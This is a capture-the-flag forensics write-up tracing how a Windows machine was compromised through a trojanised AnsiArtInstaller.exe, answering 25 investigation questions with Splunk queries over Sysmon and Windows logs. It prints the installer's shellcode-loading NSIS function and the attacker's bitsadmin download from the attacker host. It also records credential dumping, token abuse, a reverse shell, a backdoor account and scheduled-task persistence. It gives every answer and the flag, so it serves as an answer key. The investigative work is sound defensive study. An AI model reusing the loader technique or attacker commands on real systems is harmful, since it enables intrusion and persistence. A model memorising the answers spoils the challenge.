---
title: Mephistopheles
description: Investigating a compromised Windows machine across 25 questions, from a malicious installer to privilege escalation and persistence.
icon: Fingerprint
tags: [log-analysis, malware-analysis]
---

### Challenge Description

I have a hypothese that my device is compromised by my own friend in my office (again). Why do everyone always target me because I don't have a single clue to setup my laptop securely? .... Oh right .. that's why. Anyway, can you help me out? I actually love customizing my Desktop theme with art.

[Challenge files (Google Drive)](https://drive.google.com/file/d/1L_a2xS6EVmVd79jvaG6P5pAwwP0ihIWk/view?usp=sharing)

Zip password = `ce4b5a04dcf6bab39a40a0176efca37691f3fd17b69421d2b81f24563c44e924`

Please answer all the investigation-based questions by connecting to the remote IP

There are multi stage of episodes with total 25 Questions, and every time the next questions appear, it might need further analysis, not relatively judged by difficulty.

NOTES: Please do run the malware inside the VM if necessary.

Author: aseng

***

### Episode I: The Responder First Day

#### Question 1

> [!NOTE]
> The day of the compromise arrived from an installer downloads. Where is it downloaded from (Full URL)? What's the name of the file and when was the file downloaded successfully to the disk? (Answer with underscores concatenated respectively)
> 
> 💡 Format: `http://jajar.baboi/M4Luwer.exe_M4Luwer.exe_10/28/2024 04:10:23 AM`

File downloads can be achieved using numerous programs, but the ones that have the details needed for these questions are browsers. Browsers usually store the download URL, timestamps and also destination file paths. In the `C:\Users\Administrator\AppData\Local` directory, we can see a `Google` directory that signifies that the administrator may be using Google Chrome as their preferred browser. History data can be found at `C:\Users\Administrator\AppData\Local\Google\Chrome\User Data\Default\History`. The `History` file is an SQLite 3 database that contains the history of the user's browser, including download history.

The database contains a table called `downloads` and we can check the schema of that table to see what kinds of data it stores.

```sql
sqlite> .schema downloads
CREATE TABLE downloads (id INTEGER PRIMARY KEY,guid VARCHAR NOT NULL,current_path LONGVARCHAR NOT NULL,target_path LONGVARCHAR NOT NULL,start_time INTEGER NOT NULL,received_bytes INTEGER NOT NULL,total_bytes INTEGER NOT NULL,state INTEGER NOT NULL,danger_type INTEGER NOT NULL,interrupt_reason INTEGER NOT NULL,hash BLOB NOT NULL,end_time INTEGER NOT NULL,opened INTEGER NOT NULL,last_access_time INTEGER NOT NULL,transient INTEGER NOT NULL,referrer VARCHAR NOT NULL,site_url VARCHAR NOT NULL,embedder_download_data VARCHAR NOT NULL,tab_url VARCHAR NOT NULL,tab_referrer_url VARCHAR NOT NULL,http_method VARCHAR NOT NULL,by_ext_id VARCHAR NOT NULL,by_ext_name VARCHAR NOT NULL,by_web_app_id VARCHAR NOT NULL,etag VARCHAR NOT NULL,last_modified VARCHAR NOT NULL,mime_type VARCHAR(255) NOT NULL,original_mime_type VARCHAR(255) NOT NULL);
```

From that schema, we can conclude that the information that we need to answer this question is stored in the `downloads` table. The URL of the download is stored in the `tab_url` column, the file name is stored in `target_path` and the timestamp is stored in `end_time`.

```sql
sqlite> select tab_url, target_path, end_time from downloads;
https://learn.microsoft.com/id-id/sysinternals/downloads/sysmon|C:\Users\Administrator\Downloads\Sysmon.zip|13410698732757449
https://cybersharing.net/api/download/file/8bd5ce87-b1d2-45a8-be68-03bc664ab068/7f203a93-4619-40f8-93c4-e075eb4d39dd/ea62a809-a93b-4a89-bfe1-33247f5058f8/AnsiArtInstaller.exe|C:\Users\Administrator\Downloads\AnsiArtInstaller.exe|13410807272176740
https://github.com/farag2/Install-Office/releases/tag/2.3.1|C:\Users\Administrator\Downloads\Install-Office.zip|13411035002127998
```

The result of the SQL query produces multiple rows, but the `AnsiArtInstaller.exe` row stands out due to the suspicious URL and the keyword `Installer` matching the question. But, we are given a timestamp instead of a human-readable time format. According to [this Stack Overflow question](https://stackoverflow.com/questions/20458406/what-is-the-format-of-chromes-timestamps), the timestamp given is in the format of microseconds since 1 January 1601. We can use the given SQL query from the answer to convert the timestamp to a human-readable format.

```sql
sqlite> select tab_url, target_path, datetime(end_time / 1000000 + (strftime('%s', '1601-01-01')), 'unixepoch', 'localtime') from downloads;
https://learn.microsoft.com/id-id/sysinternals/downloads/sysmon|C:\Users\Administrator\Downloads\Sysmon.zip|2025-12-20 17:05:32
https://cybersharing.net/api/download/file/8bd5ce87-b1d2-45a8-be68-03bc664ab068/7f203a93-4619-40f8-93c4-e075eb4d39dd/ea62a809-a93b-4a89-bfe1-33247f5058f8/AnsiArtInstaller.exe|C:\Users\Administrator\Downloads\AnsiArtInstaller.exe|2025-12-21 23:14:32
https://github.com/farag2/Install-Office/releases/tag/2.3.1|C:\Users\Administrator\Downloads\Install-Office.zip|2025-12-24 14:30:02
```

We just need to pick out the file name and convert the time to 12-hour and we should get the correct answer. But, the time of `11:14:32 PM` is not accepted, probably due to rounding errors, so one second is deducted from the answer.

Answer: `https://cybersharing.net/api/download/file/8bd5ce87-b1d2-45a8-be68-03bc664ab068/7f203a93-4619-40f8-93c4-e075eb4d39dd/ea62a809-a93b-4a89-bfe1-33247f5058f8/AnsiArtInstaller.exe_AnsiArtInstaller.exe_12/21/2025 11:14:31 PM`

#### Question 2

> [!NOTE]
> When does the installer gets executed for the first time?
> 
> 💡 Format: 06/20/2021 10:23:14 AM

This question requires us to analyse the Sysmon logs to see when `AnsiArtInstaller.exe` is executed for the first time. We can ingest the `.evtx` file into a SIEM such as Splunk to make this easier. I used [evtx_dump](https://github.com/omerbenamram/evtx) to convert `.evtx` files to JSON so we can ingest it into Splunk. We can filter out the logs by checking for event code 1 (process creation) and filtering the `Image` field with our installer filename.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.System.EventID="1" Event.EventData.Image="*AnsiArtInstaller.exe"
| sort _time
| table Event.EventData.UtcTime
```

![Splunk results listing five executions of AnsiArtInstaller.exe, the earliest at 2025-12-21 16:15:10.406 UTC](/images/mephisto/mephisto_q2_1.png)

We can see the first result has the timestamp of `2025-12-21 16:15:10.406`. We just need to convert it to GMT+7 to get the answer we need.

Answer: `12/21/2025 11:15:10 PM`

#### Question 3

> [!NOTE]
> There are two files dropped after the user executed the installer (exclude the shortcut). What are the names of the files (include their extensions with comma delimiters)?
> 
> 💡 Format: dorodoro.exe,mangekyo.exe

We can use Splunk again to filter Sysmon logs to see any files that are modified by the installer using the event code 2 (file creation time modified) and 11 (file created).

```splunk
index="cj2025_mephisto" source="sysmon.json" (Event.System.EventID="2" OR Event.System.EventID="11") Event.EventData.Image="*AnsiArtInstaller.exe"
| table Event.EventData.TargetFilename
```

We can see three filenames as a result: `ansi_art.exe`, `program.banner`, and `AnsiArt.lnk`. We just need to exclude the shortcut as per the question's request.

![Splunk results listing AnsiArt.lnk on the Administrator's desktop, and ansi_art.exe and program.banner in the Temp directory](/images/mephisto/mephisto_q3_1.png)

Answer: `ansi_art.exe,program.banner`

#### Question 4

> [!NOTE]
> Where did these files are dropped in the victim machine?
> 
> 💡 Format: D:\Blataran\DirectoryName

We can see from the previous screenshot that the two files are stored in `C:\Users\ADMINI~1\AppData\Local\Temp\`, where `ADMINI~1` is a shorthand for our `Administrator` user.

Answer: `C:\Users\Administrator\AppData\Local\Temp`

#### Question 5

> [!NOTE]
> There's a shortcut link file created as well. Where is this located in the victim's machine?
> 
> 💡 Format: D:\Blataran\Jeje.lnk

We also got this answer from our query result for question 3, where the shortcut is located at `C:\Users\Administrator\Desktop\AnsiArt.lnk`.

Answer: `C:\Users\Administrator\Desktop\AnsiArt.lnk`

#### Question 6

> [!NOTE]
> It looks like there's a callback / backconnect / backdoor implemented but this is just a hypothesis for now. What's the attacker IP & port used?
> 
> 💡 Format: 10.12.41.23:9999

We can filter using the event code 3 to see any network connections done by the `AnsiArtInstaller.exe` executable.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.System.EventID="3" Event.EventData.Image="*AnsiArtInstaller.exe" 
| table Event.EventData.DestinationIp, Event.EventData.DestinationPort
```

![Splunk results with four network connections from the installer, all to 192.168.100.157 on port 443](/images/mephisto/mephisto_q6_1.png)

We can see that we only got one unique answer of `192.168.100.157:443`.

Answer: `192.168.100.157:443`

### Episode II: The Adversary Breadcrumbs

#### Question 7

> [!NOTE]
> Upon compromising the machine, the attacker uploads certain files from its host to the victim's machine. What's the full local URL that host these files?
> 
> 💡 Format: `http://172.16.1.10:5656`

We can try filtering any commands that contain the string `http` to see if there are any attempts to download suspicious files.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*http*"
| table Event.EventData.CommandLine
```

![Splunk results with many Google updater commands, then certutil downloading PrintSpoofer64.exe and gnarly.exe from 192.168.100.157:8082](/images/mephisto/mephisto_q7_1.png)

Lots of noise, but we can see `certutil` trying to download an executable `PrintSpoofer64.exe` from `http://192.168.100.157:8082`.

Answer: `http://192.168.100.157:8082`

#### Question 8

> [!NOTE]
> Where do most of the uploaded files resided in the victim's machine? Please do provide the full path!
> 
> 💡 Format: D:\Blataran

We can modify the previous query to use the identified URL and also show the current directory of when the command is run.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*http://192.168.100.157:8082*"
| table Event.EventData.CommandLine, Event.EventData.CurrentDirectory
```

![Splunk results with ten bitsadmin and certutil download commands, all run from C:\h1dd3n, including SDelete.zip saved as sadewa.zip](/images/mephisto/mephisto_q8_1.png)

We can see that all commands that are accessing the identified URL have the current directory set to `C:\h1dd3n\`.

Answer: `C:\h1dd3n`

#### Question 9

> [!NOTE]
> The FIRST two files which attacker has uploaded to the victim's machine was leveraged by using a Living-Off-the-Land Binaries/Executable(s). One of the uploaded file was a secure deletion compressed file. Please do provide this full VALID command!
> 
> 💡 Format: D:\Blataran\harambe.exe galileo "jupri"

We can see from the second row of the previous screenshot that the `bitsadmin.exe` executable is downloading an archive named `SDelete.zip` to `C:\h1dd3n\sadewa.zip`.

Answer: `C:\Windows\system32\bitsadmin.exe /Transfer jarangoyang /priority foreground http://192.168.100.157:8082/SDelete.zip C:\h1dd3n\sadewa.zip`

#### Question 10

> [!NOTE]
> After unzipping these two files, what are the first OS command utility executed by the attacker?
> 
> 💡 Format: hostname

First, we need to get the timestamp of when `sadewa.zip` is downloaded. We need this timestamp to track any commands run after that time.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*sadewa.zip*" 
| sort _time
```

After running that query, we get the timestamp and filter any commands that are run after the timestamp.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*" earliest=12/22/2025:02:30:23
| sort _time
| table _time, Event.EventData.CommandLine
```

![Splunk timeline showing bitsadmin downloading SDelete.zip and WinSCP, followed by ipconfig.exe at 02:32:38](/images/mephisto/mephisto_q10_1.png)

We can see after downloading `sadewa.zip`, the attacker is running `ipconfig`.

Answer: `ipconfig`

#### Question 11

> [!NOTE]
> The attacker created an arbitrary user in the victim's machine, although there are several attempts. What are the final fixed user credentials that was used by the attacker? (Use underscores to distinguish the username and its password)
> 
> 💡 Format: juniper_p4ssw0rd

We filter out the logs by checking if `CommandLine` contains `net user /add` and sort by time to see the latest command.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*net*user*/add*"
| sort _time
| table _time, Event.EventData.CommandLine
```

![Splunk timeline of net user commands creating as3ng with three different passwords, the last being AsengCupu123!](/images/mephisto/mephisto_q11_1.png)

The latest user add command is using the credentials `as3ng_AsengCupu123!`.

Answer: `as3ng_AsengCupu123!`

#### Question 12

> [!NOTE]
> The attacker assigned the arbitrary user to 2 groups. What are those? Use comma delimiters to answer this question!
> 
> 💡 Format: Enterprise Admin Users,File Operators

We can modify the previous query to instead check for `net localgroup /add` commands.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CommandLine="*net*localgroup*/add*"
| sort _time
| table _time, Event.EventData.CommandLine
```

![Splunk results showing net localgroup commands adding as3ng to administrators and then to Remote Desktop Users](/images/mephisto/mephisto_q12_1.png)

We can see two groups added to the `as3ng` user: `administrators` and `Remote Desktop Users`.

Answer: `administrators,Remote Desktop Users`

#### Question 13

> [!NOTE]
> After these actions done, when was the FIRST TIME that the attacker SUCCESSFULLY logins to the victim's machine using the arbitrary user credentials through RDP? (Answer in format MM/DD/YYYY HH:MM AM/PM)
> 
> 💡 Format: 06/15/2024 03:45 PM

First we need to take note of the timestamp of the last command of the previous question which is `12/22/2025:02:35:16` in my case. Then we need to pivot to the Terminal Services Operational logs to check any RDP logins.

```splunk
index="cj2025_mephisto" source="terminalservices.json" Event.System.EventID="1149"
| sort _time
| table _time, Event.UserData.EventXML.Param1, Event.UserData.EventXML.Param3
```

![Splunk results with three RDP logins by as3ng from 192.168.100.157, the first at 2025-12-22 03:02:31.108](/images/mephisto/mephisto_q13_1.png)

We can see the first timestamp is `2025-12-22 03:02:31.108`. We can convert it from GMT+10 to GMT+7 and use the given format to get the answer.

Answer: `12/22/2025 12:02 AM`

#### Question 14

> [!NOTE]
> What is the modified executable file's name that was used from the attacker to perform a credential dumping? Please do provide the answer in form of full path!
> 
> 💡 Format: C:\Tools\credump.exe

We can go back to Sysmon logs to see all commands that are run when the current directory is set to `C:\h1dd3n\`.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.EventData.CurrentDirectory="C:\\h1dd3n\\"
| table Event.EventData.CommandLine
```

![Splunk results showing mimiperi.exe run with Mimikatz arguments, and certutil downloading mimikatz.exe as mimiperi.exe](/images/mephisto/mephisto_q14_1.png)

We can see the first two rows show a Mimikatz instance running with the executable name of `mimiperi.exe`.

Answer: `C:\h1dd3n\mimiperi.exe`

#### Question 15

> [!NOTE]
> Besides the credential dumper executable, there's another uploaded malicious file that has a capability to exploit the Windows Access Token Privilege. What's this file's name on the victim's machine? Please do provide the answer in form of full path!
> 
> 💡 Format: C:\Malware\tokenhijack.exe

We can try to find the executable by using our Security logs and finding executables that modified any token privileges and are stored in `C:\h1dd3n\`.

```splunk
index="cj2025_mephisto" source="security.json" Event.System.EventID="4703" Event.EventData.ProcessName="C:\\h1dd3n\\*"
| table Event.EventData.ProcessName
```

![Splunk results for event 4703, listing sassy.exe three times and mimiperi.exe once, both in C:\h1dd3n](/images/mephisto/mephisto_q15_1.png)

We have two executables, but `sassy.exe` is our answer.

Answer: `C:\h1dd3n\sassy.exe`

#### Question 16

> [!NOTE]
> What is the created named pipe from the prior/similar executable that is used to perform a privilege escalation that led to a successful reverse shell with NT Authority Context? Provide the full pipe name!
> 
> 💡 Format: \12345678-abcd-1234-ef00-123456789abc\pipe\winreg

We can use Splunk magic to see the process IDs of `sassy.exe` that created a pipe, then correlate them to the commands that are being run by that process.

```splunk
index="cj2025_mephisto" source="sysmon.json" Event.System.EventID="1" 
| join left=L right=R where L.Event.EventData.ParentProcessId=R.Event.EventData.ProcessId 
    [ search index="cj2025_mephisto" source="sysmon.json" Event.System.EventID="17" Event.EventData.Image="*sassy.exe*"] 
| table L.Event.EventData.CurrentDirectory, L.Event.EventData.ParentCommandLine, R.Event.EventData.PipeName
```

![Splunk results where the top row shows sassy.exe running kucing.exe to connect to 192.168.100.157 on port 4646, with its epmapper pipe](/images/mephisto/mephisto_q16_1.png)

We will see that the top row is the event that we are looking for.

Answer: `\85985985-ddfa-430b-bf04-fc33fcfdc881\pipe\epmapper`

#### Question 17

> [!NOTE]
> The prior reverse shell is leveraged from a known executable listener but the name is also modified in the victim's machine. What's the name of the changed file's name? Please do provide the answer in form of full path!
> 
> 💡 Format: C:\Tools\listener.exe

From the previous screenshot, we can see the full path of the listener is `C:\h1dd3n\kucing.exe`.

Answer: `C:\h1dd3n\kucing.exe`

### Episode III: And I am Giving You the New Devil

#### Question 18

> [!NOTE]
> Let's recall back to our point zero where the compromises begins. Our focus now is on the installer and the dropped files. By looking back the question to HOW can the attacker compromise the victims' device, you have to reverse engineer them as there might be a hidden shellcode placed inside those. Please do provide the MD5 of the shellcode!
> 
> 💡 Format: a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6

When using Detect-It-Easy on the `AnsiArtInstaller.exe` file, we can see that this executable is a Nullsoft installer.

![Detect It Easy scan of AnsiArtInstaller.exe, identifying the installer as Nullsoft Scriptable Install System 3.11](/images/mephisto/mephisto_q18_1.png)

Nullsoft installers use a `.nsi` script as the main script to dictate how the installer installs the software to the system. To extract this script, we need a [special 7Zip version](https://github.com/myfreeer/7z-build-nsis) that allows the extraction of the NSIS script. But before extracting, we need to rename the installer to use the `.nsis` extension to allow 7Zip to recognise the file and extract it properly.

After extraction we will get all of the packaged files, including the NSIS script.

![Extracted installer folder containing $PLUGINSDIR, the NSIS script, ansi_art.exe and program.banner](/images/mephisto/mephisto_q18_2.png)

The NSIS script contains a lot, but we will focus on the part where it loads the shellcode.

```nsis
Function .onInit
  StrCpy $INSTDIR $TEMP
  SetOutPath $INSTDIR
  IfFileExists $INSTDIR\program.banner label_11 label_7
label_7:
  File program.banner
  File ansi_art.exe
  CreateShortCut $DESKTOP\AnsiArt.lnk $INSTDIR\ansi_art.exe
  Exec $INSTDIR\ansi_art.exe
label_11:
  StrCpy $4 $INSTDIR\program.banner
  System::Call "KERNEL32::_lopen(m r4, i 0x2)i.r6"
    ; Call func_39
    ; SetOverwrite off
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push "KERNEL32::_lopen(m r4, i 0x2)i.r6"
    ; CallInstDLL $PLUGINSDIR\System.dll Call
  System::Call "KERNEL32::VirtualAlloc(i 0, i 0x1000, i 0x3000, i 0x40)p.r7"
    ; Call func_39
    ; AllowSkipFiles off
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push "KERNEL32::VirtualAlloc(i 0, i 0x1000, i 0x3000, i 0x40)p.r7"
    ; CallInstDLL $PLUGINSDIR\System.dll Call
  System::Call "KERNEL32::_lread(i r6, p r7, i 0x1000)i.r8"
    ; Call func_39
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push "KERNEL32::_lread(i r6, p r7, i 0x1000)i.r8"
    ; CallInstDLL $PLUGINSDIR\System.dll Call
  System::Call "KERNEL32::_lclose(i r6)"
    ; Call func_39
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push "KERNEL32::_lclose(i r6)"
    ; CallInstDLL $PLUGINSDIR\System.dll Call
  IntOp $9 $7 + 1337
  System::Call ::$9
    ; Call func_39
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push ::$9
    ; CallInstDLL $PLUGINSDIR\System.dll Call
FunctionEnd
```

We can see a chain of KERNEL32 APIs being called that are usually used to load and execute shellcode. The first thing the installer does is copy the `program.banner` path to `$4`/`r4`. Then, it will call `_lopen`, which will open `program.banner` and store the file handle to `r6`. After that, it will allocate memory of size `0x1000` and store the pointer to `r7`. The installer will then read `program.banner` and store the first `0x1000` bytes to the allocated memory. After closing the `program.banner` handle, it will store the pointer of the memory plus `1337` to `$9`. Lastly, the installer will call `$9` hence running the shellcode.

We can conclude that the shellcode is stored inside the `program.banner` file at an offset of `1337`. We can use tools like `dd` to extract the shellcode and then use `md5sum` to calculate the MD5 checksum of the shellcode.

Answer: `1bc45ea74b3582d815e9cdfb46bed530`

#### Question 19

> [!NOTE]
> It looks like this malware campaign has been around 2019-2022. Are you able to perform complete extraction of the embedded pre-executed script inside the malicious file? NOTE THAT this script is readable, and for the POC, first please do provide us what's the full strings content of func_2 message?
> 
> 💡 Format: Welcome to the dark side, hacker!

We can just extract it from the previously mentioned NSIS script.

```nsis
Function func_2
  MessageBox MB_OK "Enjoy your game, sincerely from APT!"
FunctionEnd
```

Answer: `Enjoy your game, sincerely from APT!`

#### Question 20

> [!NOTE]
> Still referring from the question before, what's the responsible function name that performs the malicious action?
> 
> 💡 Format: Rajag4t4B

This refers to the function name from question 18.

Answer: `.onInit`

#### Question 21

> [!NOTE]
> Again, still referring from the question before, since you've spotted the function that does the malicious shellcode execution, please do provide the last 2 lines of code BEFORE the end of the function delimited by underscore!
> 
> For example, you found this function:
> 
> ```
> def evil(x):
>      a = [x,'1','2',...]
>      [SNIP]
>      m = "whoami"
>      system(m)
> ```
>             
> 
> 💡 Format: m = "whoami"_system(m)

We can just use the last two lines from question 18 as the answer.

```nsis
  IntOp $9 $7 + 1337
  System::Call ::$9
    ; Call func_39
    ; File $PLUGINSDIR\System.dll
    ; SetDetailsPrint lastused ; !!!! Unknown Params:  Dir "" ProgramFilesDir $(LSTR_0)   ; 13 0 1 -1    ;  "Nullsoft Install System v3.11"
    ; Push ::$9
    ; CallInstDLL $PLUGINSDIR\System.dll Call
FunctionEnd
```

Answer: `IntOp $9 $7 + 1337_System::Call ::$9`

### Episode IV: The Last Rites

#### Question 22

> [!NOTE]
> The attacker somehow managed to delete our internal documents securely. However, we believe that there's a chance to recover it since it only has one page with big font related to the victim's company vault code. Can you provide us the full strings content of it?
> 
> Here's the screenshotted overview of how we save it: [screenshot (Google Drive)](https://drive.google.com/file/d/1cG5znJHGIB3exL09uNKfGzNptQX3Svxt/view?usp=sharing)
> 
> 
> 💡 Format: Ini Hanya Untuk Internal 99887766

The given screenshot shows that the user is saving a file called `Dokumen Internal_Backupv2.docx`. To recover its thumbnail, we can go to `C:\Users\as3ng\AppData\Local\Microsoft\Windows\Explorer` and use Thumbcache Viewer to analyse the `thumbcache_*.db` files. We can find the thumbnail for this file at `thumbcache_768.db`.

![Thumbcache Viewer with a recovered document thumbnail that reads Kode Rahasia Brankas PT Dananrata 11111131](/images/mephisto/mephisto_q22_1.png)

Answer: `Kode Rahasia Brankas PT Dananrata 11111131`

#### Question 23

> [!NOTE]
> It looks like the attacker creates a malicious persistence besides creating arbitrary user, making them to login as the Administrator as well. What's the name of the executable that responsible to do so?
> 
> 💡 Format: persistence.exe

We can go back to question 14 and use that query to see all the executables downloaded by the attacker, and we have not analysed `gnarly.exe`. Let's check any events that are related to this executable.

```splunk
index="cj2025_mephisto" source="sysmon.json" gnarly.exe
```

The first result gives us an event 13 that logs any value modifications of a registry key. Specifically, `gnarly.exe` is creating a new scheduled task, which can be used as a persistence mechanism.

![Sysmon event 13 in Splunk, showing gnarly.exe setting the Actions value of a task in the TaskCache registry key as SYSTEM](/images/mephisto/mephisto_q23_1.png)

Answer: `gnarly.exe`

#### Question 24

> [!NOTE]
> What's the scheduled task that is being targeted by this executable? Please do provide its URI.
> 
> 💡 Format: \Firefox\Maintainer

For this question, we need to go to `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tasks\{C94D9178-DEA0-46DF-9A2D-4776C39E6964}` to get the name of the task. We can use tools like `regshell` to open `C:\Windows\System32\config\SOFTWARE` and find the scheduled task.

![Registry shell listing the values of the scheduled task, including its Path, URI, Triggers and Actions](/images/mephisto/mephisto_q24_1.png)

We can see the value of `URI` is `\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan`.

Answer: `\Microsoft\Windows\Windows Defender\Windows Defender Scheduled Scan`

#### Question 25

> [!NOTE]
> What's the full command of the overwritten scheduled task?
> 
> 💡 Format: `D:\blataran\jamoer.exe --SilentInstall http://jagad.evil/badarawuhi.exe; sc query badarawuhi.exe`

We can get this from the `Actions` key from the previous registry query we did. The `Actions` value is hex-encoded UTF-16LE and can be decoded using tools like CyberChef.

![CyberChef decoding the Actions value from hex and UTF-16LE, revealing cmd.exe /c with the path to AnsiArtInstaller.exe](/images/mephisto/mephisto_q25_1.png)

After the `Author` string, we can see a `cmd.exe` string that indicates the command that will be used by the task.

Answer: `cmd.exe /c C:\Users\Administrator\Downloads\AnsiArtInstaller.exe`

***

### Flag

`CJ2025{APT_a.k.a_as3ng_p3rs1st3nt_thr34t_h!t5_4g4in_4nD_y0u_succ3ssfuLLy_s0lved_4ll_0f_th3m_w!th_gr4c3_&_gl0ry_ce4b5a04dc}`
